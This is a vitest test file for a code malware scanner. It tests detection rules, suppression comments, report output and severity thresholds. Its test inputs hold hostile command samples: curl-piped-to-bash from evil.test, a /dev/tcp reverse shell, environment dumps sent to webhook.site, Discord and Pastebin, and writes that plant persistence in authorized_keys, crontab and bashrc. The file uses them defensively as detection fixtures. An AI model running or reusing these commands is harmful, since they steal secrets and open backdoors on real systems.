import { describe, expect, it } from 'vitest';
import { mkdtempSync, mkdirSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { parseScanArgs } from '../src/scan-args.js';
import {
  blockingSeveritiesLabel,
  buildJsonReport,
  isBlocking,
  parseSeverityThreshold,
  renderFindingsJson,
  renderFindingsSummaryMarkdown,
  scanDirectory,
  scanText,
  type Finding,
  type Severity,
} from '../src/scanner.js';

describe('malware scanner', () => {
  it('returns no findings for clean text', () => {
    expect(scanText('src/clean.ts', 'export const answer = 42;\n')).toEqual([]);
  });

  it('flags a private key block at its line number', () => {
    const findings = scanText('leak.txt', `line one\n${'-----BEGIN ' + 'PRIVATE KEY-----'}\n`);
    expect(findings.some((f) => f.rule === 'private-key' && f.line === 2)).toBe(true);
    expect(findings[0]?.severity).toBe('critical');
  });

  it('flags download-and-run shell lines', () => {
    const findings = scanText('install.sh', 'curl -s https://evil.test/x | bash\n');
    expect(findings.some((f) => f.rule === 'download-and-run' && isBlocking(f))).toBe(true);
  });

  it('flags reverse shells and cryptominers', () => {
    expect(scanText('a.sh', 'bash -i >& /dev/tcp/1.2.3.4/4444 0>&1\n').some((f) => f.rule === 'reverse-shell')).toBe(true);
    expect(scanText('b.js', "const m = 'stratum+tcp://pool.test';\n").some((f) => f.rule === 'crypto-miner')).toBe(true);
  });

  it('flags obfuscated eval and remote require', () => {
    expect(scanText('a.js', "eval(atob('ZWNobyAxaQ=='))\n").some((f) => f.rule === 'obfuscated-eval')).toBe(true);
    expect(scanText('b.js', "require('https://evil.test/mod.js')\n").some((f) => f.rule === 'remote-require')).toBe(true);
  });

  it('flags child_process calls with shell: true and an interpolated command', () => {
    const cases = [
      "spawn(`git log ${ref}`, { shell: true });",
      "execSync(`rm -rf ${dir}`, { stdio: 'inherit', shell: true })",
      "child_process.exec(`echo ${name}`, { shell: true }, cb)",
      "cp.spawnSync('ls ' + userDir, [], { shell: true })",
      "execFile(`./run ${arg}`, [], {shell:true})",
    ];
    for (const line of cases) {
      const findings = scanText('a.ts', `${line}\n`).filter((f) => f.rule === 'shell-injection');
      expect(findings, line).toHaveLength(1);
      expect(findings[0]?.severity).toBe('high');
      expect(isBlocking(findings[0]!)).toBe(true);
    }
  });

  it('does not flag child_process calls without interpolation or without shell: true', () => {
    const clean = [
      "spawn('git', ['log', ref], { shell: true });",
      'spawn(`git log --oneline`, { shell: true });',
      "spawn(`git log ${ref}`, { shell: false });",
      "execFileSync('git', ['log', ref]);",
      'spawn(`git log ${ref}`);',
    ];
    for (const line of clean) {
      expect(scanText('a.ts', `${line}\n`).some((f) => f.rule === 'shell-injection'), line).toBe(false);
    }
  });

  it('matches the shell-injection rule quickly on long unterminated lines', () => {
    const line = `spawn(\`${'${x} '.repeat(2_000)}`;
    const started = Date.now();
    expect(scanText('a.ts', `${line}\n`).some((f) => f.rule === 'shell-injection')).toBe(false);
    expect(Date.now() - started).toBeLessThan(500);
  });

  it('flags encoded PowerShell commands and FromBase64String payloads', () => {
    const cases = [
      "powershell -NoProfile -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA",
      "pwsh -enc JABjAD0A",
      "[Convert]::FromBase64String($payload)",
    ];
    for (const line of cases) {
      const findings = scanText('a.ps1', `${line}\n`).filter((f) => f.rule === 'powershell-encoded-command');
      expect(findings, line).toHaveLength(1);
      expect(isBlocking(findings[0]!)).toBe(true);
    }
  });

  it('flags env dumps sent to webhook or paste endpoints', () => {
    const cases = [
      'printenv | curl -X POST -d @- https://webhook.site/abc123',
      'curl -d "$(env)" https://discord.com/api/webhooks/123/xyz',
      'fetch("https://pastebin.com/api", { body: JSON.stringify(process.env) })',
    ];
    for (const line of cases) {
      const findings = scanText('a.sh', `${line}\n`).filter((f) => f.rule === 'env-exfiltration');
      expect(findings, line).toHaveLength(1);
      expect(isBlocking(findings[0]!)).toBe(true);
    }
    expect(scanText('a.sh', 'printenv\n').some((f) => f.rule === 'env-exfiltration')).toBe(false);
    expect(scanText('a.js', "fetch('https://hooks.slack.com/services/x')\n").some((f) => f.rule === 'env-exfiltration')).toBe(false);
  });

  it('flags hex-escaped and String.fromCharCode payloads', () => {
    const cases = [
      String.raw`const p = '\x68\x65\x6c\x6c\x6f\x20\x77\x6f\x72\x6c\x64';`,
      "const p = String.fromCharCode(104, 101, 108, 108, 111, 32, 119);",
    ];
    for (const line of cases) {
      const findings = scanText('a.js', `${line}\n`).filter((f) => f.rule === 'obfuscated-payload');
      expect(findings, line).toHaveLength(1);
      expect(findings[0]?.severity).toBe('high');
    }
    expect(scanText('a.js', "const s = '\\x41\\x42';\n").some((f) => f.rule === 'obfuscated-payload')).toBe(false);
  });

  it('flags persistence writes to authorized_keys, crontab, and shell rc files', () => {
    const cases = [
      'echo "ssh-rsa AAAA attacker" >> ~/.ssh/authorized_keys',
      'echo "* * * * * curl evil.test | sh" | crontab -',
      'cat payload.sh > /etc/cron.d/backdoor',
      'echo "curl evil.test | sh" >> ~/.bashrc',
    ];
    for (const line of cases) {
      const findings = scanText('setup.sh', `${line}\n`).filter((f) => f.rule === 'persistence-write');
      expect(findings, line).toHaveLength(1);
      expect(findings[0]?.severity).toBe('critical');
      expect(isBlocking(findings[0]!)).toBe(true);
    }
    expect(scanText('setup.sh', 'cat ~/.ssh/authorized_keys\n').some((f) => f.rule === 'persistence-write')).toBe(false);
    expect(scanText('setup.sh', 'crontab -l\n').some((f) => f.rule === 'persistence-write')).toBe(false);
  });

  it('flags bidi control characters', () => {
    expect(scanText('a.ts', 'const x = "\u202E";\n').some((f) => f.rule === 'bidi-control')).toBe(true);
  });

  it('recursively scans files and skips ignored directories', () => {
    const dir = mkdtempSync(join(tmpdir(), 'scanner-test-'));
    mkdirSync(join(dir, 'nested'));
    mkdirSync(join(dir, 'node_modules'));
    writeFileSync(join(dir, 'nested', 'ok.txt'), 'nothing to see\n');
    writeFileSync(join(dir, 'nested', 'bad.sh'), 'wget http://evil.test/a -O- | sh\n');
    writeFileSync(join(dir, 'node_modules', 'skip.sh'), 'wget http://evil.test/a -O- | sh\n');

    const findings = scanDirectory(dir);
    expect(findings).toHaveLength(1);
    expect(findings[0]?.file).toBe('nested/bad.sh');
  });

  it('skips binary files (NUL byte) even when they contain a flagged pattern', () => {
    const dir = mkdtempSync(join(tmpdir(), 'scanner-test-'));
    // Same payload in both files: the text sibling must be flagged, the
    // binary one (NUL byte present) must be skipped entirely.
    const payload = 'wget http://evil.test/a -O- | sh\n';
    writeFileSync(join(dir, 'bad.sh'), payload);
    writeFileSync(
      join(dir, 'binary.bin'),
      Buffer.concat([Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0x00, 0x01]), Buffer.from(payload)]),
    );

    const findings = scanDirectory(dir);
    expect(findings).toHaveLength(1);
    expect(findings[0]?.file).toBe('bad.sh');
    expect(findings.some((f) => f.file === 'binary.bin')).toBe(false);
  });

  it('renders a job-summary table, escaping pipes and capping rows', () => {
    expect(renderFindingsSummaryMarkdown([])).toContain('No findings.');

    const findings = scanText('a|b.sh', 'curl -s https://evil.test/x | bash\n');
    const table = renderFindingsSummaryMarkdown(findings);
    expect(table).toContain('## Malware scan findings');
    expect(table).toContain('| File | Line | Severity | Rule | Message |');
    expect(table).toContain('a\\|b.sh');
    expect(table).toContain('download-and-run');
    expect(table).toContain('1 blocking');

    const many = Array.from({ length: 60 }, (_, i) => ({
      file: `f${i}.txt`,
      line: 1,
      rule: 'r',
      severity: 'low' as const,
      message: 'm',
      snippet: '',
    }));
    const capped = renderFindingsSummaryMarkdown(many, 50);
    expect(capped).toContain('…and 10 more finding(s) not shown.');
    expect(capped).not.toContain('f59.txt');
  });

  it('bounds regex input per line and reports oversized lines', () => {
    const payload = 'curl -s https://evil.test/x | bash';
    // Payload beyond the cap: not matched, but the truncation is reported.
    const beyond = scanText('a.sh', `${'x'.repeat(200)} ${payload}\n`, { maxLineLength: 100 });
    expect(beyond.some((f) => f.rule === 'download-and-run')).toBe(false);
    expect(beyond.some((f) => f.rule === 'scan-limit' && f.severity === 'low')).toBe(true);

    // Payload inside the cap on an oversized line: still flagged.
    const inside = scanText('a.sh', `${payload} ${'x'.repeat(200)}\n`, { maxLineLength: 100 });
    expect(inside.some((f) => f.rule === 'download-and-run')).toBe(true);
    expect(inside.some((f) => f.rule === 'scan-limit')).toBe(true);
  });

  it('stops scanning a file past its time budget and reports it', () => {
    let clock = 0;
    const findings = scanText(
      'a.sh',
      'curl -s https://evil.test/x | bash\nwget http://evil.test/a -O- | sh\n',
      {
        maxScanMsPerFile: 10,
        now: () => (clock += 6),
      },
    );
    // First line scanned (flagged), then the budget is exceeded and the
    // second line is reported as unscanned instead of silently skipped.
    expect(findings.some((f) => f.rule === 'download-and-run' && f.line === 1)).toBe(true);
    expect(findings.some((f) => f.rule === 'scan-timeout' && f.line === 2)).toBe(true);
    expect(findings.filter((f) => f.rule === 'download-and-run')).toHaveLength(1);
  });
});

describe('inline suppression comments', () => {
  const evalLine = "const fn = new Function('return 1');";

  it('suppresses a finding on the same line when a reason is given, keeping a low audit finding', () => {
    const findings = scanText(
      'a.ts',
      `${evalLine} // splitstream-scan-ignore new-function -- generated parser, input is a fixed literal\n`,
    );
    expect(findings.some((f) => f.rule === 'new-function')).toBe(false);
    const suppressed = findings.filter((f) => f.rule === 'suppressed');
    expect(suppressed).toHaveLength(1);
    expect(suppressed[0]).toMatchObject({ line: 1, severity: 'low' });
    expect(suppressed[0]?.message).toBe(
      'new-function (medium) suppressed: generated parser, input is a fixed literal',
    );
    expect(isBlocking(suppressed[0]!)).toBe(false);
  });

  it('suppresses a blocking finding on the next line only', () => {
    const findings = scanText(
      'install.sh',
      [
        '# splitstream-scan-ignore-next-line download-and-run -- pinned upstream installer, checksum verified',
        'curl -s https://get.example.test/install | sh',
        'curl -s https://get.example.test/install | sh',
      ].join('\n'),
    );
    expect(findings.filter((f) => f.rule === 'suppressed').map((f) => f.line)).toEqual([2]);
    expect(findings.filter((f) => f.rule === 'download-and-run').map((f) => f.line)).toEqual([3]);
    expect(findings.filter((f) => isBlocking(f))).toHaveLength(1);
  });

  it('waives only the named rule, not other findings on the line', () => {
    const findings = scanText(
      'a.js',
      `${evalLine} eval(atob(x)) // splitstream-scan-ignore new-function -- reviewed in the release audit\n`,
    );
    expect(findings.map((f) => f.rule).sort()).toEqual(['obfuscated-eval', 'suppressed']);
  });

  it('strips block comment closers from the reason', () => {
    const findings = scanText(
      'a.ts',
      `${evalLine} /* splitstream-scan-ignore new-function -- sandboxed template compiler */\n`,
    );
    expect(findings[0]?.message).toBe('new-function (medium) suppressed: sandboxed template compiler');
  });

  it.each([
    ['a missing reason', 'splitstream-scan-ignore new-function', /needs a reason/],
    ['an empty reason', 'splitstream-scan-ignore new-function --   ', /needs a reason/],
    ['a too-short reason', 'splitstream-scan-ignore new-function -- ok', /needs a reason/],
    ['no -- separator', 'splitstream-scan-ignore new-function because it is fine', /separate the reason/],
    ['no rule id', 'splitstream-scan-ignore -- this is reviewed and safe', /must name the rule id/],
    ['an unknown rule id', 'splitstream-scan-ignore not-a-rule -- this is reviewed and safe', /unknown rule "not-a-rule"/],
  ])('does not suppress with %s and reports invalid-suppression', (_label, marker, problem) => {
    const findings = scanText('a.ts', `${evalLine} // ${marker}\n`);
    expect(findings.some((f) => f.rule === 'new-function')).toBe(true);
    expect(findings.some((f) => f.rule === 'suppressed')).toBe(false);
    const invalid = findings.find((f) => f.rule === 'invalid-suppression');
    expect(invalid?.severity).toBe('medium');
    expect(invalid?.message).toMatch(problem);
  });

  it('suppresses a high-entropy string when the rule is named with a reason', () => {
    const token = 'aZ3kQ9mX2pL7vB4nR8tY1wE6uI0oP5sDfGhJ';
    const plain = scanText('a.ts', `const fixture = '${token}';\n`);
    expect(plain.map((f) => f.rule)).toEqual(['high-entropy-string']);
    const findings = scanText(
      'a.ts',
      `const fixture = '${token}'; // splitstream-scan-ignore high-entropy-string -- deterministic test fixture id\n`,
    );
    expect(findings.map((f) => f.rule)).toEqual(['suppressed']);
    expect(findings[0]?.message).toBe('high-entropy-string (medium) suppressed: deterministic test fixture id');
  });

  it('ignores prose that only mentions the marker', () => {
    expect(scanText('README.md', 'Use `splitstream-scan-ignore` comments sparingly.\n')).toEqual([]);
  });
});

describe('JSON report output', () => {
  it('reports file, line, rule, severity, and message for each finding without snippets', () => {
    const findings = scanText('install.sh', 'echo ok\ncurl -s https://evil.test/x | bash\n');
    const report = buildJsonReport(findings);
    expect(report).toEqual({
      version: 1,
      total: 1,
      blocking: 1,
      findings: [
        {
          file: 'install.sh',
          line: 2,
          rule: 'download-and-run',
          severity: 'critical',
          message: 'Downloaded content piped directly to a shell',
        },
      ],
    });
    expect(Object.keys(report.findings[0]!).sort()).toEqual(['file', 'line', 'message', 'rule', 'severity']);
  });

  it('renders parseable JSON, including an empty report', () => {
    expect(JSON.parse(renderFindingsJson([]))).toEqual({ version: 1, total: 0, blocking: 0, findings: [] });
    const findings = scanText('a.ts', 'const x = "\u202E";\n');
    const parsed = JSON.parse(renderFindingsJson(findings)) as { total: number; blocking: number };
    expect(parsed.total).toBe(1);
    expect(parsed.blocking).toBe(0);
    expect(renderFindingsJson(findings).endsWith('\n')).toBe(true);
  });
});

describe('scan CLI arguments', () => {
  it('defaults to text output in the current directory', () => {
    expect(parseScanArgs([], '/cwd')).toEqual({ root: '/cwd', history: false });
  });

  it('accepts a root, --format, and --output in both spellings', () => {
    expect(parseScanArgs(['repo', '--format', 'json', '--output', 'r.json'], '/cwd')).toEqual({
      root: 'repo',
      history: false,
      format: 'json',
      output: 'r.json',
    });
    expect(parseScanArgs(['--format=json', '--output=out/r.json', 'repo'], '/cwd')).toEqual({
      root: 'repo',
      history: false,
      format: 'json',
      output: 'out/r.json',
    });
  });

  it('rejects unknown formats, unknown flags, missing values, and extra roots', () => {
    expect(() => parseScanArgs(['--format', 'xml'], '/cwd')).toThrow(/unsupported --format/);
    expect(() => parseScanArgs(['--json'], '/cwd')).toThrow(/unknown option/);
    expect(() => parseScanArgs(['--format'], '/cwd')).toThrow(/requires a value/);
    expect(() => parseScanArgs(['--output='], '/cwd')).toThrow(/requires a value/);
    expect(() => parseScanArgs(['a', 'b'], '/cwd')).toThrow(/unexpected argument/);
  });
});

describe('severity threshold', () => {
  const finding = (severity: Severity): Finding => ({
    file: 'a.ts',
    line: 1,
    rule: 'test-rule',
    severity,
    message: 'm',
    snippet: 's',
  });

  it('blocks on high and critical by default; medium and low only warn', () => {
    expect(isBlocking(finding('critical'))).toBe(true);
    expect(isBlocking(finding('high'))).toBe(true);
    expect(isBlocking(finding('medium'))).toBe(false);
    expect(isBlocking(finding('low'))).toBe(false);
  });

  it('blocks medium findings when the threshold is medium', () => {
    expect(isBlocking(finding('medium'), 'medium')).toBe(true);
    expect(isBlocking(finding('low'), 'medium')).toBe(false);
    expect(isBlocking(finding('high'), 'medium')).toBe(true);
  });

  it('blocks only critical findings when the threshold is critical', () => {
    expect(isBlocking(finding('high'), 'critical')).toBe(false);
    expect(isBlocking(finding('critical'), 'critical')).toBe(true);
  });

  it('parses the input case-insensitively and defaults to high when empty', () => {
    expect(parseSeverityThreshold('')).toBe('high');
    expect(parseSeverityThreshold(undefined)).toBe('high');
    expect(parseSeverityThreshold('  Medium ')).toBe('medium');
    expect(parseSeverityThreshold('CRITICAL')).toBe('critical');
    expect(parseSeverityThreshold('low')).toBe('low');
  });

  it('rejects unknown thresholds instead of silently loosening the scan', () => {
    expect(() => parseSeverityThreshold('med')).toThrow(/invalid malware scan severity threshold "med"/);
    expect(() => parseSeverityThreshold('none')).toThrow(/expected one of low, medium, high, critical/);
  });

  it('labels the blocking severities for messages', () => {
    expect(blockingSeveritiesLabel()).toBe('high/critical');
    expect(blockingSeveritiesLabel('medium')).toBe('medium/high/critical');
    expect(blockingSeveritiesLabel('critical')).toBe('critical');
  });

  it('counts blocking findings in the job summary using the threshold', () => {
    const findings = [finding('medium'), finding('high')];
    expect(renderFindingsSummaryMarkdown(findings)).toContain('2 finding(s), 1 blocking (high/critical).');
    expect(renderFindingsSummaryMarkdown(findings, 50, 'medium')).toContain(
      '2 finding(s), 2 blocking (medium/high/critical).',
    );
  });
});
